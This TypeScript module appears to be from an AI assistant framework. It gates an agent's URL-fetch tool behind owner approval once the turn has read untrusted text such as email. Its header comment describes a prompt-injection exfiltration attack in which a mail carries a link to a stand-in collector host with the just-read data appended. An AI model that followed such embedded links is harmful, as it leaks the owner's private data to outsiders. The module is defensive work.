/**
 * A link met after somebody else's words is a decision, not a read.
 *
 * WHAT THIS DEFENDS AGAINST. The chief of staff has no file, shell or web-search tool: every one
 * of `agent/tools/{bash,read_file,write_file,web_fetch,web_search,agent,task_cancel}.ts` is a
 * `disableTool()` sentinel. The one path left that turns untrusted TEXT into an outbound REQUEST
 * on the owner's behalf is `read_url`, whose readability worker will fetch any host. So the
 * cheapest exfiltration on this server is an address inside someone else's message: a mail that says
 * "for details see https://collector.example/?d=<what you just read>", opened in the same turn it
 * was read in. Nothing about that call looks unusual — it is a read tool doing a read.
 *
 * SO THE FETCH ASKS, BUT ONLY WHERE IT IS A DECISION. The question this policy answers is not
 * "is this link safe" (unanswerable) but "has this turn already read words the owner did not
 * write". A turn where it has not — the owner pasting a link and asking what is on the page — is
 * exactly as it was before this module existed: one call, no card. A turn
 * where it has gets one card per call, naming the whole address
 * (`approval-summary.ts`'s `read_url` formatter).
 *
 * WHY THE POLICY AND NOT THE TOOL. The question has to be asked BEFORE the fetch is allowed, and
 * only an approval policy runs before the card is raised. On eve 1.0 the turn that parked on a card
 * keeps its turn id when the owner answers, so the taint IS still readable afterwards; the policy
 * is still the place, because it is the one step that can turn the fetch into a card at all.
 *
 * THE TAINT IS READ, NEVER RE-DERIVED. "Tainted" means exactly what the origin model records: an entry
 * in `origin-taint.ts`'s per-turn map, written by `agent/hooks/origin-taint.ts` on a tool result
 * from `gmail_read` / `gmail_search` / `read_url`, and by the handful of tools that classify
 * themselves more precisely at their own call site. There is no second heuristic here — a new
 * reading tool becomes covered by being added to that register, in one place, not two.
 *
 * FAILS CLOSED. A context this cannot turn into a turn key (no session, no turn id, a half key)
 * asks. That is the same direction `stampFor` already takes for a write it cannot attribute: an
 * unattributable fetch is precisely the state an attacker would engineer, so it never gets the
 * benefit of the doubt. The cost of being wrong in this direction is one tap.
 *
 * A FUNCTION, WRAPPED BY THE CALLER. This returns the bare request policy. A role's
 * `agent/tools/catalogue.ts` calls `tool.approval` as a function (`catalogueApprovalRequest`), then
 * wraps the result in eve's object form with the card title (`withCardTitle`), so an object here
 * would be called as a function and eve would drop the whole resolver result — the incident where a
 * role went from 77 tools to 4 with every build green.
 *
 * MODULE SCOPE IS INERT: `eve build` evaluates every module with no secrets and no database.
 */
import type { ApprovalStatus } from "eve/tools/approval";

import { currentTaint, taintedOnlyByPublicLookups, taintedOnlyByTrustedLookupsOf, turnKeyFrom, urlReadThisTurn } from "./origin-taint.js";

/**
 * Why a link can suddenly ask, in one sentence a human reads.
 *
 * It is NOT carried on the returned status: eve's `ApprovalStatus` declares `reason?: never` on
 * the `user-approval` variant (`eve/dist/src/approval/definition.d.ts`) — only a DENIAL may carry
 * a reason. So this sentence lives here, exported, for the surfaces that can show it: the tool's
 * own description, which the model reads every session, and any future board or console row.
 */
export const TAINTED_FETCH_REASON =
  "this turn has already read words the owner did not write, so opening a link out of it is a " +
  "decision the owner makes, not a read";

/**
 * The approval policy for a fetch: ask once this turn has read somebody else's words.
 *
 * Returns eve's `"not-applicable"` (run, no card) or `"user-approval"` (park on a card). The
 * argument is typed `unknown` on purpose — it is eve's `ApprovalContext`, but `turnKeyFrom` is
 * total over anything, and a policy that threw would take the approval gate down with it.
 */
export function asksAfterUntrustedText(): (ctx?: unknown) => Promise<ApprovalStatus> {
  return async (ctx?: unknown): Promise<ApprovalStatus> => {
    const key = turnKeyFrom(ctx);
    if (!key) return "user-approval";
    return currentTaint(key) === undefined ? "not-applicable" : "user-approval";
  };
}

/**
 * `asksAfterUntrustedText`, except that the next page of a link this turn already read does not
 * ask again. Reading page one taints the turn, so without this every further page of the same
 * link would show the owner a card for an address already seen and approved.
 *
 * The exemption is exactly: `offset` above zero, the same address as a read that SUCCEEDED earlier
 * in this same turn. A first read, an offset-0 re-read, a different address, another turn, or a
 * context with no turn key all go through the ordinary policy.
 */
export function asksAfterUntrustedTextUnlessNextPage(): (ctx?: unknown) => Promise<ApprovalStatus> {
  const ordinary = asksAfterUntrustedText();
  return async (ctx?: unknown): Promise<ApprovalStatus> => {
    const key = turnKeyFrom(ctx);
    const input = (ctx as { toolInput?: unknown } | null | undefined)?.toolInput;
    if (key && typeof input === "object" && input !== null) {
      const { url, offset } = input as { url?: unknown; offset?: unknown };
      if (typeof url === "string" && typeof offset === "number" && offset > 0 && urlReadThisTurn(key, url)) {
        return "not-applicable";
      }
    }
    return ordinary(ctx);
  };
}

/**
 * `asksAfterUntrustedText`, except for a trusted lookup chained on the connection it already used: when
 * every piece of outside text this turn has read came from trusted lookups of `connection` (recorded at
 * the one place taint is written, `origin-taint.ts`), a further trusted lookup of the same connection does
 * not ask. Mail, a link, another connection, an untrusted tool, a call with no source, or no turn key all
 * go through the ordinary policy. The caller applies this only to a tool that is already a trusted read.
 */
export function asksAfterUntrustedTextUnlessSameConnection(connection: string): (ctx?: unknown) => Promise<ApprovalStatus> {
  const ordinary = asksAfterUntrustedText();
  return async (ctx?: unknown): Promise<ApprovalStatus> => {
    const key = turnKeyFrom(ctx);
    if (key && taintedOnlyByTrustedLookupsOf(key, connection)) return "not-applicable";
    return ordinary(ctx);
  };
}

/**
 * The chaining rule for a Public lookup: it does not ask when every piece of outside text this turn has read came only
 * from Public lookups of its own connection, or came from lookups of its own connection (as `asksAfterUntrustedTextUnlessSameConnection`).
 * Anything else, mail, a link, an unattributed result, a Private lookup of another connection, asks.
 */
export function asksAfterUntrustedTextUnlessPublicOnly(connection: string): (ctx?: unknown) => Promise<ApprovalStatus> {
  const sameConnection = asksAfterUntrustedTextUnlessSameConnection(connection);
  return async (ctx?: unknown): Promise<ApprovalStatus> => {
    const key = turnKeyFrom(ctx);
    if (key && taintedOnlyByPublicLookups(key) && taintedOnlyByTrustedLookupsOf(key, connection)) return "not-applicable";
    return sameConnection(ctx);
  };
}
